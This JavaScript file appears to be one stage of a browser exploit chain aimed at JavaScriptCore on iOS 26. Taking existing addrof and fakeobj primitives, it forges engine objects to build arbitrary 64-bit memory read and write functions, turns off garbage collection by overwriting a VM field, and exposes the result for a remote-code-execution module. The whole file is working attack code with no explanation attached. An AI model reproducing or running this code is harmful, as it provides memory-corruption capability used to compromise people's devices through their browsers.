/**
 * ios26_scribble.js — rce_module 同源 scribble R/W（不依赖 0x20 堆间距）
 */
(function () {
  'use strict';

  function ensureBigIntHelpers() {
    if (typeof BigInt.fromDouble === 'function') return;
    var ab = new ArrayBuffer(8);
    var f64 = new Float64Array(ab);
    var u32 = new Uint32Array(ab);
    var u64 = new BigUint64Array(ab);
    BigInt.fromDouble = function (v) { f64[0] = v; return u64[0]; };
    BigInt.prototype.asDouble = function () { u64[0] = this; return f64[0]; };
    BigInt.prototype.asInt32s = function () {
      u64[0] = this;
      var lo = u32[0];
      var hi = u32[1];
      if (lo >= 0x80000000) lo = (lo - 0x100000000) & 0xffffffff;
      return [lo, hi];
    };
    BigInt.prototype.add = function (other) {
      return typeof other === 'bigint' ? this + other : this + BigInt(other);
    };
    BigInt.prototype.sub = function (other) {
      return typeof other === 'bigint' ? this - other : this - BigInt(other);
    };
  }

  function buildScribbleRW(addrof, fakeobj) {
    ensureBigIntHelpers();
    var junk0 = new Array(4).fill(1.1);
    junk0[0] = 1.1;
    junk0[1] = 1.1;
    var scribble_element = new Array(4).fill(1.1);
    scribble_element[0] = 1.1;
    scribble_element[1] = 1.1;
    var results = new Array(2).fill(1.1);
    results[0] = 1.1;
    results[1] = 1.1;
    var change_scribble_holder = { p1: fakeobj(0x0108240700006000n), p2: scribble_element };
    var change_scribble = fakeobj(addrof(change_scribble_holder) + 0x10n);
    var i;
    for (i = 0; i < 2; i++) {
      results[i] = (i === 0 ? change_scribble : junk0)[0];
    }
    change_scribble_holder.p1 = results[0];

    scribble_element.p3 = 1.1;
    scribble_element[0] = 1.1;

    var double_array_cell = (function () {
      var ab = new ArrayBuffer(8);
      var f64 = new Float64Array(ab);
      var u64 = new BigUint64Array(ab);
      f64[0] = change_scribble[0];
      return u64[0];
    })();
    change_scribble_holder.p1 = fakeobj(double_array_cell);
    var original_cell = change_scribble[0];

    var read64_biguint64arr = new BigUint64Array(4);
    var read64_str = '\u4444'.repeat(0x10);
    try { [][read64_str]; } catch (e) {}

    function write64(addr, value) {
      change_scribble[0] = original_cell;
      change_scribble[1] = (addr + 0x10n).asDouble();
      if (value === 0n) {
        scribble_element.p3 = 1;
        delete scribble_element.p3;
      } else if (value < 0x2000000000000n) {
        scribble_element.p3 = fakeobj(value);
      } else if (value <= 0x7ff2000000000000n || (value >= 0x8002000000000000n && value <= 0xfff0000000000000n)) {
        scribble_element.p3 = value.sub(0x2000000000000n).asDouble();
      } else {
        var off_addr = addr + 8n;
        var off_val = read64(off_addr);
        var parts = value.asInt32s();
        scribble_element.p3 = parts[0];
        change_scribble[1] = (addr + 0x14n).asDouble();
        scribble_element.p3 = parts[1];
        write64(off_addr, off_val);
      }
      return true;
    }

    change_scribble[1] = addrof(read64_biguint64arr).add(8n).asDouble();
    var read64_float64arr_bytes = (function () {
      var ab2 = new ArrayBuffer(8);
      var f642 = new Float64Array(ab2);
      var u642 = new BigUint64Array(ab2);
      f642[0] = scribble_element[1];
      return u642[0];
    })();
    read64_biguint64arr[0] = 0x10000000006n;
    read64_biguint64arr[1] = read64_float64arr_bytes.add(0x10n);
    change_scribble[1] = addrof(read64_str).add(8n).asDouble();
    scribble_element[0] = read64_float64arr_bytes.asDouble();

    function read64(addr) {
      read64_biguint64arr[1] = addr;
      return BigInt(read64_str.charCodeAt(0))
        | (BigInt(read64_str.charCodeAt(1)) << 16n)
        | (BigInt(read64_str.charCodeAt(2)) << 32n)
        | (BigInt(read64_str.charCodeAt(3)) << 48n);
    }

    function read32(addr) {
      read64_biguint64arr[1] = addr;
      return BigInt(read64_str.charCodeAt(0)) | (BigInt(read64_str.charCodeAt(1)) << 16n);
    }

    function write8(ptr, u8) {
      var value = read64(ptr);
      value &= ~0xffn;
      value |= BigInt(u8 & 0xff);
      write64(ptr, value);
    }

    function disableGC() {
      try {
        var vm = read64(read64(addrof(globalThis).add(0x10n)).add(0x38n));
        write64(vm.add(0xc0n).add(0x241n), 0n);
      } catch (e) {}
    }

    disableGC();

    return { read64: read64, write64: write64, read32: read32, write8: write8 };
  }

  if (typeof globalThis !== 'undefined') {
    globalThis.buildIOS26ScribbleRW = buildScribbleRW;
  }
})();
